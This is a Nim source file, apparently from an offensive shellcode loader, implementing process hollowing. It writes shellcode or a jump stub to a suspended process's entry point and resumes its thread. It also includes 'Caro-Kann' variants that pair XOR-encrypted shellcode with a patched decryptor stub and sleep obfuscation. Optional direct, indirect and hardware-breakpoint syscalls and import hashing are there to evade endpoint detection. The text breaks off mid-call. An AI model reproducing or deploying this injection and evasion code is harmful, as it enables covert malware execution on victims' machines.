
#═══════════════════════════════════════════════════════════════
# PROCESS HOLLOWING: Replace legitimate process with shellcode
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_PROCESS_HOLLOWING:
    proc hollowProcess(pi: PROCESS_INFORMATION, shellcode: seq[byte]): bool =
      # Process Hollowing: Write shellcode to process entry point
      when defined(VERBOSE):
        echo "[*] Starting process hollowing technique"
        echo &"[*] Target process: PID {pi.dwProcessId}"

      var
        nBytes: SIZE_T
        tmp: ULONG
        status: NTSTATUS

      # Step 1: Get PEB address using NtQueryInformationProcess
      var bi: PROCESS_BASIC_INFORMATION

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtQueryInformationProcess(
          pi.hProcess,
          0,  # ProcessBasicInformation
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueryInformationProcess failed: {status:#x}"
          return false
      else:
        # WinAPI fallback - load NtQueryInformationProcess from ntdll.dll
        when defined(iatHashing):
          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            getNtQueryInformationProcess()
          )
          if pNtQueryInformationProcess == nil:
            when defined(VERBOSE):
              echo "[!] Failed to get NtQueryInformationProcess address"
            return false
        else:
          let hNtdll = GetModuleHandleA("ntdll.dll")
          if hNtdll == 0:
            when defined(VERBOSE):
              echo "[!] Failed to get ntdll.dll handle"
            return false

          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            GetProcAddress(hNtdll, "NtQueryInformationProcess")
          )
          if pNtQueryInformationProcess == nil:
            when defined(VERBOSE):
              echo "[!] Failed to get NtQueryInformationProcess address"
            return false

        status = pNtQueryInformationProcess(
          pi.hProcess,
          0,  # ProcessBasicInformation
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueryInformationProcess failed: {status:#x}"
          return false

      when defined(VERBOSE):
        echo &"[+] Got PEB base address: {cast[int](bi.PebBaseAddress):#x}"

      # Step 2: Read image base address from PEB+0x10
      var imageBaseBytes: array[8, byte]
      var ptrImageBaseAddress = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          ptrImageBaseAddress,
          addr imageBaseBytes,
          sizeof(PVOID),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtReadVirtualMemory (image base) failed: {status:#x}"
          return false
      else:
        if ReadProcessMemory(pi.hProcess, ptrImageBaseAddress, addr imageBaseBytes, sizeof(PVOID), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] ReadProcessMemory (image base) failed"
          return false

      var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

      when defined(VERBOSE):
        echo &"[+] Image base address: {cast[int](imageBaseAddress):#x}"

      # Step 3: Read first 0x200 bytes of PE structure to find entry point
      var peData: array[0x200, byte]

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          imageBaseAddress,
          addr peData,
          len(peData),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtReadVirtualMemory (PE headers) failed: {status:#x}"
          return false
      else:
        if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] ReadProcessMemory (PE headers) failed"
          return false

      # Step 4: Parse PE headers to find entry point
      # e_lfanew is at offset 0x3c in DOS header
      var e_lfanew: uint32
      copyMem(addr e_lfanew, addr peData[0x3c], 4)

      when defined(VERBOSE):
        echo &"[+] e_lfanew (PE header offset): {e_lfanew:#x}"

      # AddressOfEntryPoint is at offset 0x28 from PE header start (in Optional Header)
      var entrypointRvaOffset = e_lfanew + 0x28
      var entrypointRva: uint32
      copyMem(addr entrypointRva, addr peData[cast[int](entrypointRvaOffset)], 4)

      when defined(VERBOSE):
        echo &"[+] Entry point RVA: {entrypointRva:#x}"

      # Calculate absolute entry point address
      var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

      when defined(VERBOSE):
        echo &"[+] Entry point address: {cast[uint64](entrypointAddress):#x}"

      # For large shellcodes, we can't fit them at entry point - allocate separate memory
      # and write a jump stub at entry point
      const MAX_ENTRY_POINT_SIZE = 4096  # If shellcode fits in a page, write directly

      if len(shellcode) <= MAX_ENTRY_POINT_SIZE:
        # Small shellcode - write directly to entry point (original approach)
        when defined(VERBOSE):
          echo "[*] Small shellcode - writing directly to entry point"

        # Step 5: Change entry point memory to RW
        var protectAddress = entrypointAddress
        var shellcodeLength = cast[SIZE_T](len(shellcode))
        var oldProtect: ULONG

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectAddress,
            addr shellcodeLength,
            PAGE_READWRITE,
            addr oldProtect
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
            return false
        else:
          var oldProt: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, shellcodeLength, PAGE_READWRITE, addr oldProt) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx failed"
            return false
          oldProtect = cast[ULONG](oldProt)

        when defined(VERBOSE):
          echo "[+] Changed entry point memory to RW"

        # Step 6: Write shellcode
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(
            pi.hProcess,
            entrypointAddress,
            unsafeAddr shellcode[0],
            len(shellcode),
            addr nBytes
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory failed: {status:#x}"
            return false
        else:
          if WriteProcessMemory(pi.hProcess, entrypointAddress, unsafeAddr shellcode[0], len(shellcode), addr nBytes) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Wrote {nBytes} bytes of shellcode to entry point"

        # Step 7: Change to RX
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectAddress,
            addr shellcodeLength,
            PAGE_EXECUTE_READ,
            addr tmp
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (RX) failed: {status:#x}"
            return false
        else:
          var tmpProt1: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, shellcodeLength, PAGE_EXECUTE_READ, addr tmpProt1) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (RX) failed"
            return false

        when defined(VERBOSE):
          echo "[+] Changed memory to RX"

      else:
        # Large shellcode - allocate separate memory and write jump stub at entry point
        when defined(VERBOSE):
          echo "[*] Large shellcode - allocating separate memory and writing jump stub"

        # Step 5a: Allocate memory for shellcode
        var shellcodeAddr: PVOID = nil
        var shellcodeSize = cast[SIZE_T](len(shellcode))

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtAllocateVirtualMemory(
            pi.hProcess,
            addr shellcodeAddr,
            0,
            addr shellcodeSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory failed: {status:#x}"
            return false
        else:
          shellcodeAddr = VirtualAllocEx(
            pi.hProcess,
            nil,
            shellcodeSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if shellcodeAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx failed for shellcode"
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated {shellcodeSize} bytes at: {cast[int](shellcodeAddr):#x}"

        # Step 5b: Write shellcode to allocated memory
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(
            pi.hProcess,
            shellcodeAddr,
            unsafeAddr shellcode[0],
            len(shellcode),
            addr nBytes
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory (shellcode) failed: {status:#x}"
            return false
        else:
          if WriteProcessMemory(pi.hProcess, shellcodeAddr, unsafeAddr shellcode[0], len(shellcode), addr nBytes) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory (shellcode) failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Wrote {nBytes} bytes of shellcode"

        # Step 5c: Protect shellcode memory to RX
        var protectAddrShellcode = shellcodeAddr
        var protectSizeShellcode = shellcodeSize

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectAddrShellcode,
            addr protectSizeShellcode,
            PAGE_EXECUTE_READ,
            addr tmp
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (shellcode RX) failed: {status:#x}"
            return false
        else:
          var tmpProt2: DWORD
          if VirtualProtectEx(pi.hProcess, shellcodeAddr, shellcodeSize, PAGE_EXECUTE_READ, addr tmpProt2) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (shellcode RX) failed"
            return false

        when defined(VERBOSE):
          echo "[+] Protected shellcode memory to RX"

        # Step 5d: Build jump stub (jmp to shellcode address)
        # x64: mov rax, address ; jmp rax  (12 bytes)
        var jumpStub: array[12, byte]
        jumpStub[0] = 0x48  # REX.W prefix
        jumpStub[1] = 0xB8  # mov rax, imm64
        # Copy 64-bit address (little endian)
        copyMem(addr jumpStub[2], addr shellcodeAddr, 8)
        jumpStub[10] = 0xFF  # jmp rax
        jumpStub[11] = 0xE0

        when defined(VERBOSE):
          echo &"[*] Jump stub: mov rax, {cast[int](shellcodeAddr):#x}; jmp rax"

        # Step 5e: Change entry point to RW (only 12 bytes)
        var protectAddress = entrypointAddress
        var stubLength = cast[SIZE_T](len(jumpStub))
        var oldProtect: ULONG

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectAddress,
            addr stubLength,
            PAGE_READWRITE,
            addr oldProtect
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (entry point) failed: {status:#x}"
            return false
        else:
          var oldProt: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubLength, PAGE_READWRITE, addr oldProt) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (entry point) failed"
            return false
          oldProtect = cast[ULONG](oldProt)

        when defined(VERBOSE):
          echo "[+] Changed entry point to RW"

        # Step 5f: Write jump stub to entry point
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(
            pi.hProcess,
            entrypointAddress,
            addr jumpStub[0],
            len(jumpStub),
            addr nBytes
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory (stub) failed: {status:#x}"
            return false
        else:
          if WriteProcessMemory(pi.hProcess, entrypointAddress, addr jumpStub[0], len(jumpStub), addr nBytes) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory (stub) failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Wrote {nBytes} bytes of jump stub to entry point"

        # Step 5g: Change entry point to RX
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectAddress,
            addr stubLength,
            PAGE_EXECUTE_READ,
            addr tmp
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (entry point RX) failed: {status:#x}"
            return false
        else:
          var tmpProt3: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubLength, PAGE_EXECUTE_READ, addr tmpProt3) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (entry point RX) failed"
            return false

        when defined(VERBOSE):
          echo "[+] Changed entry point to RX"

      # Step 8: Resume thread to execute shellcode
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtResumeThread(pi.hThread, addr tmp)
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {status:#x}"
          return false
      else:
        let result = ResumeThread(pi.hThread)
        if result == cast[DWORD](-1):
          when defined(VERBOSE):
            echo "[!] ResumeThread failed"
          return false

      when defined(VERBOSE):
        echo "[+] Resumed hollowed process - shellcode executing at entry point"

      return true

  when USE_PROCESS_HOLLOWING and USE_CARO_KANN:
    # Caro-Kann + Process Hollowing: Write encrypted shellcode + decryptor stub to entry point
    proc caroKannHollow(pi: PROCESS_INFORMATION, encryptedShellcode: seq[byte], xorKey: uint32): bool =
      when defined(VERBOSE):
        echo "[*] Starting Caro-Kann hollowing technique"
        echo &"[*] Target process: PID {pi.dwProcessId}"

      var
        nBytes: SIZE_T
        tmp: ULONG
        status: NTSTATUS

      # Step 1: Get PEB address and find entry point (same as regular hollowing)
      var bi: PROCESS_BASIC_INFORMATION

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtQueryInformationProcess(
          pi.hProcess,
          0,
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          return false
      else:
        when defined(iatHashing):
          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            getNtQueryInformationProcess()
          )
          if pNtQueryInformationProcess == nil:
            return false
          status = pNtQueryInformationProcess(
            pi.hProcess,
            0,
            addr bi,
            cast[ULONG](sizeof(bi)),
            addr tmp
          )
          if status != 0:
            return false
        else:
          let hNtdll = GetModuleHandleA("ntdll.dll")
          if hNtdll == 0:
            return false
          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            GetProcAddress(hNtdll, "NtQueryInformationProcess")
          )
          if pNtQueryInformationProcess == nil:
            return false
          status = pNtQueryInformationProcess(
            pi.hProcess,
            0,
            addr bi,
            cast[ULONG](sizeof(bi)),
            addr tmp
          )
          if status != 0:
            return false

      # Step 2: Read image base from PEB+0x10
      var imageBaseBytes: array[8, byte]
      var ptrImageBaseAddress = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          ptrImageBaseAddress,
          addr imageBaseBytes,
          sizeof(PVOID),
          addr nBytes
        )
        if status != 0:
          return false
      else:
        if ReadProcessMemory(pi.hProcess, ptrImageBaseAddress, addr imageBaseBytes, sizeof(PVOID), addr nBytes) == 0:
          return false

      var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

      # Step 3: Read PE headers
      var peData: array[0x200, byte]

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          imageBaseAddress,
          addr peData,
          len(peData),
          addr nBytes
        )
        if status != 0:
          return false
      else:
        if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes) == 0:
          return false

      # Step 4: Parse PE to find entry point
      var e_lfanew: uint32
      copyMem(addr e_lfanew, addr peData[0x3c], 4)
      var entrypointRvaOffset = e_lfanew + 0x28
      var entrypointRva: uint32
      copyMem(addr entrypointRva, addr peData[cast[int](entrypointRvaOffset)], 4)
      var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

      when defined(VERBOSE):
        echo &"[+] Entry point address: {cast[uint64](entrypointAddress):#x}"

      # Step 5: Allocate memory for encrypted shellcode (RW)
      var shellcodeAddr: PVOID = nil
      var shellcodeSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtAllocateVirtualMemory(
          pi.hProcess,
          addr shellcodeAddr,
          0,
          addr shellcodeSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status != 0:
          return false
      else:
        shellcodeAddr = VirtualAllocEx(pi.hProcess, nil, shellcodeSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if shellcodeAddr == nil:
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated RW memory for encrypted shellcode at: {cast[int](shellcodeAddr):#x}"

      # Step 6: Write encrypted shellcode
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtWriteVirtualMemory(
          pi.hProcess,
          shellcodeAddr,
          unsafeAddr encryptedShellcode[0],
          len(encryptedShellcode),
          addr nBytes
        )
        if status != 0:
          return false
      else:
        if WriteProcessMemory(pi.hProcess, shellcodeAddr, unsafeAddr encryptedShellcode[0], len(encryptedShellcode), addr nBytes) == 0:
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {nBytes} bytes of encrypted shellcode"

      # Step 7: Load decryptor stub from decryptprotect.bin
      const STUB_PATH = "decryptprotect.bin"
      var stubData: seq[byte]
      try:
        let stubContent = readFile(STUB_PATH)
        stubData = newSeq[byte](stubContent.len)
        for i in 0..<stubContent.len:
          stubData[i] = cast[byte](stubContent[i])
      except:
        when defined(VERBOSE):
          echo "[!] Failed to load decryptprotect.bin"
        return false

      # Step 8: Patch stub eggs with shellcode address, size, and XOR key
      when defined(VERBOSE):
        echo &"[*] Patching stub eggs with shellcode address: {cast[uint64](shellcodeAddr):#x}"

      # Find and patch Egg 1: 0x88 x 6 (shellcode address)
      var eggIndex = 0
      for i in 0..<(stubData.len - 5):
        if stubData[i] == 0x88 and stubData[i+1] == 0x88 and stubData[i+2] == 0x88 and
           stubData[i+3] == 0x88 and stubData[i+4] == 0x88 and stubData[i+5] == 0x88:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 1 (shellcode addr) at index: {i}"
          break

      if eggIndex > 0:
        copyMem(unsafeAddr stubData[eggIndex], unsafeAddr shellcodeAddr, 8)
        when defined(VERBOSE):
          echo "[+] Patched Egg 1 with shellcode address"

      # Find and patch Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (jump address)
      eggIndex = 0
      for i in 0..<(stubData.len - 12):
        if stubData[i] == 0x49 and stubData[i+1] == 0xBA and
           stubData[i+2] == 0x00 and stubData[i+3] == 0x00 and stubData[i+4] == 0x00 and
           stubData[i+5] == 0x00 and stubData[i+6] == 0x00 and stubData[i+7] == 0x00 and
           stubData[i+8] == 0x00 and stubData[i+9] == 0x00 and
           stubData[i+10] == 0x41 and stubData[i+11] == 0xFF and stubData[i+12] == 0xE2:
          eggIndex = i + 2
          when defined(VERBOSE):
            echo &"[*] Found Egg 2 (jump addr) at index: {i}"
          break

      if eggIndex > 0:
        copyMem(unsafeAddr stubData[eggIndex], unsafeAddr shellcodeAddr, 8)
        when defined(VERBOSE):
          echo "[+] Patched Egg 2 with jump address"

      # Find and patch Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode size)
      eggIndex = 0
      for i in 0..<(stubData.len - 3):
        if stubData[i] == 0xDE and stubData[i+1] == 0xAD and
           stubData[i+2] == 0x10 and stubData[i+3] == 0xAF:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 3 (shellcode size) at index: {i}"
          break

      if eggIndex > 0:
        var size32: uint32 = cast[uint32](encryptedShellcode.len)
        copyMem(unsafeAddr stubData[eggIndex], unsafeAddr size32, 4)
        when defined(VERBOSE):
          echo &"[+] Patched Egg 3 with shellcode size: {encryptedShellcode.len}"

      # Find and patch Egg 4: 0x14 0xFF 0x13 0xDE (XOR key)
      eggIndex = 0
      for i in 0..<(stubData.len - 3):
        if stubData[i] == 0x14 and stubData[i+1] == 0xFF and
           stubData[i+2] == 0x13 and stubData[i+3] == 0xDE:
          eggIndex = i
          when defined(VERBOSE):
            echo &"[*] Found Egg 4 (XOR key) at index: {i}"
          break

      if eggIndex > 0:
        var key32: uint32 = xorKey
        copyMem(unsafeAddr stubData[eggIndex], unsafeAddr key32, 4)
        when defined(VERBOSE):
          echo &"[+] Patched Egg 4 with XOR key: {xorKey:#x}"

      # Step 9: Write stub to entry point (RW first)
      var protectAddress = entrypointAddress
      var stubLength = cast[SIZE_T](stubData.len)
      var oldProtect: ULONG

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtProtectVirtualMemory(
          pi.hProcess,
          addr protectAddress,
          addr stubLength,
          PAGE_READWRITE,
          addr oldProtect
        )
        if status != 0:
          return false
      else:
        var oldProt: DWORD
        if VirtualProtectEx(pi.hProcess, entrypointAddress, stubLength, PAGE_READWRITE, addr oldProt) == 0:
          return false

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtWriteVirtualMemory(
          pi.hProcess,
          entrypointAddress,
          unsafeAddr stubData[0],
          len(stubData),
          addr nBytes
        )
        if status != 0:
          return false
      else:
        if WriteProcessMemory(pi.hProcess, entrypointAddress, unsafeAddr stubData[0], len(stubData), addr nBytes) == 0:
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {nBytes} bytes of decryptor stub to entry point"

      # Step 10: Change entry point to RX
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtProtectVirtualMemory(
          pi.hProcess,
          addr protectAddress,
          addr stubLength,
          PAGE_EXECUTE_READ,
          addr tmp
        )
        if status != 0:
          return false
      else:
        var tmpProt4: DWORD
        if VirtualProtectEx(pi.hProcess, entrypointAddress, stubLength, PAGE_EXECUTE_READ, addr tmpProt4) == 0:
          return false

      when defined(VERBOSE):
        echo "[+] Caro-Kann hollowing complete - stub at entry point, encrypted shellcode in memory"

      return true

  # Process Hollowing + Caro-Kann XOR2: Inline-generated stub at entry point
  when USE_PROCESS_HOLLOWING and USE_CARO_INLINE:
    proc hollowProcessCaroKannXor2(pi: PROCESS_INFORMATION, shellcode: seq[byte],
                                   xorKey: uint32, sleepMs: DWORD): bool =
        ## Process Hollowing + Caro-XOR2: Write inline decryptor stub to hollowed process entry point
        ## Two-stage memory: RW encrypted shellcode + RX stub at entry point
        when defined(VERBOSE):
          echo "[*] Process Hollowing + Caro-Kann XOR2"
          echo &"[*] Target PID: {pi.dwProcessId}"
          echo &"[*] XOR key: 0x{xorKey:08X}, Sleep: {sleepMs}ms"

        var nBytes: SIZE_T
        var tmp: ULONG
        var status: NTSTATUS

        # Step 1: Get PEB address
        var bi: PROCESS_BASIC_INFORMATION
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtQueryInformationProcess(pi.hProcess, 0, addr bi,
                                            cast[ULONG](sizeof(bi)), addr tmp)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtQueryInformationProcess failed: {status:#x}"
            return false
        else:
          when defined(iatHashing):
            let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
              getNtQueryInformationProcess())
            status = pNtQueryInformationProcess(pi.hProcess, 0, addr bi,
                                               cast[ULONG](sizeof(bi)), addr tmp)
            if status != 0:
              return false
          else:
            let hNtdll = GetModuleHandleA("ntdll.dll")
            let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
              GetProcAddress(hNtdll, "NtQueryInformationProcess"))
            status = pNtQueryInformationProcess(pi.hProcess, 0, addr bi,
                                               cast[ULONG](sizeof(bi)), addr tmp)
            if status != 0:
              return false

        # Step 2: Read image base from PEB+0x10
        var imageBaseBytes: array[8, byte]
        var ptrImageBaseAddress = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, ptrImageBaseAddress,
                                       addr imageBaseBytes, sizeof(PVOID), addr nBytes)
          if status != 0:
            return false
        else:
          if ReadProcessMemory(pi.hProcess, ptrImageBaseAddress, addr imageBaseBytes,
                              sizeof(PVOID), addr nBytes) == 0:
            return false

        var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))
        when defined(VERBOSE):
          echo &"[+] Image base: {cast[int](imageBaseAddress):#x}"

        # Step 3: Read PE headers to find entry point
        var peData: array[0x200, byte]
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, imageBaseAddress, addr peData,
                                       len(peData), addr nBytes)
          if status != 0:
            return false
        else:
          if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData,
                              len(peData), addr nBytes) == 0:
            return false

        # Parse PE structure (offset 0x3C = e_lfanew)
        let peOffset = cast[ptr uint32](addr peData[0x3C])[]
        let entrypointRVA = cast[ptr uint32](addr peData[peOffset + 0x28])[]
        let entrypointAddress = cast[PVOID](cast[int64](imageBaseAddress) + cast[int64](entrypointRVA))

        when defined(VERBOSE):
          echo &"[+] Entry point RVA: 0x{entrypointRVA:08X}"
          echo &"[+] Entry point address: {cast[int](entrypointAddress):#x}"

        # Step 4: Encrypt shellcode with XOR32
        let encryptedShellcode = xorEncrypt32(shellcode, xorKey)

        # Step 5: Allocate RW memory for encrypted shellcode
        var payloadAddr: PVOID = nil
        var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtAllocateVirtualMemory(pi.hProcess, addr payloadAddr, 0,
                                           addr payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory (payload) failed: {status:#x}"
            return false
        else:
          payloadAddr = VirtualAllocEx(pi.hProcess, nil, payloadSize,
                                       MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if payloadAddr == nil:
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated {encryptedShellcode.len} bytes at {cast[int](payloadAddr):#x}"

        # Step 6: Write encrypted shellcode
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(pi.hProcess, payloadAddr,
                                        unsafeAddr encryptedShellcode[0],
                                        cast[SIZE_T](encryptedShellcode.len), addr nBytes)
          if status != 0:
            return false
        else:
          if WriteProcessMemory(pi.hProcess, payloadAddr, unsafeAddr encryptedShellcode[0],
                               cast[SIZE_T](encryptedShellcode.len), addr nBytes) == 0:
            return false

        # Step 7: Get function addresses for stub (addresses valid in remote process too)
        when defined(iatHashing):
          let sleepAddr = cast[pointer](getSleep())
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            # For indirect syscalls, we need NtProtectVirtualMemory - using direct kernel32 call
            let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"),
                                                             "NtProtectVirtualMemory"))
          else:
            let ntProtectAddr = cast[pointer](getVirtualProtect())
        else:
          let sleepAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"),
                                                             "NtProtectVirtualMemory"))
          else:
            let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"),
                                                             "VirtualProtect"))

        # Step 8: Generate inline Caro-Kann stub
        let stubData = generateCaroKannStub(payloadAddr, encryptedShellcode.len, xorKey,
                                           sleepMs, sleepAddr, ntProtectAddr)

        when defined(VERBOSE):
          echo &"[+] Generated {stubData.len} byte inline stub"

        # Step 9: Write stub to entry point (change to RW, write, restore to RX)
        var oldProtect: ULONG
        var protectAddr: PVOID = entrypointAddress
        var protectSize: SIZE_T = cast[SIZE_T](stubData.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddr, addr protectSize,
                                          PAGE_READWRITE, addr oldProtect)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (RW) failed: {status:#x}"
            return false

          status = NtWriteVirtualMemory(pi.hProcess, entrypointAddress,
                                        unsafeAddr stubData[0],
                                        cast[SIZE_T](stubData.len), addr nBytes)
          if status != 0:
            return false

          protectAddr = entrypointAddress
          protectSize = cast[SIZE_T](stubData.len)
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddr, addr protectSize,
                                          PAGE_EXECUTE_READ, addr oldProtect)
          if status != 0:
            return false
        else:
          var tmpProt5: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, cast[SIZE_T](stubData.len),
                             PAGE_READWRITE, addr tmpProt5) == 0:
            return false

          if WriteProcessMemory(pi.hProcess, entrypointAddress, unsafeAddr stubData[0],
                               cast[SIZE_T](stubData.len), addr nBytes) == 0:
            return false

          if VirtualProtectEx(pi.hProcess, entrypointAddress, cast[SIZE_T](stubData.len),
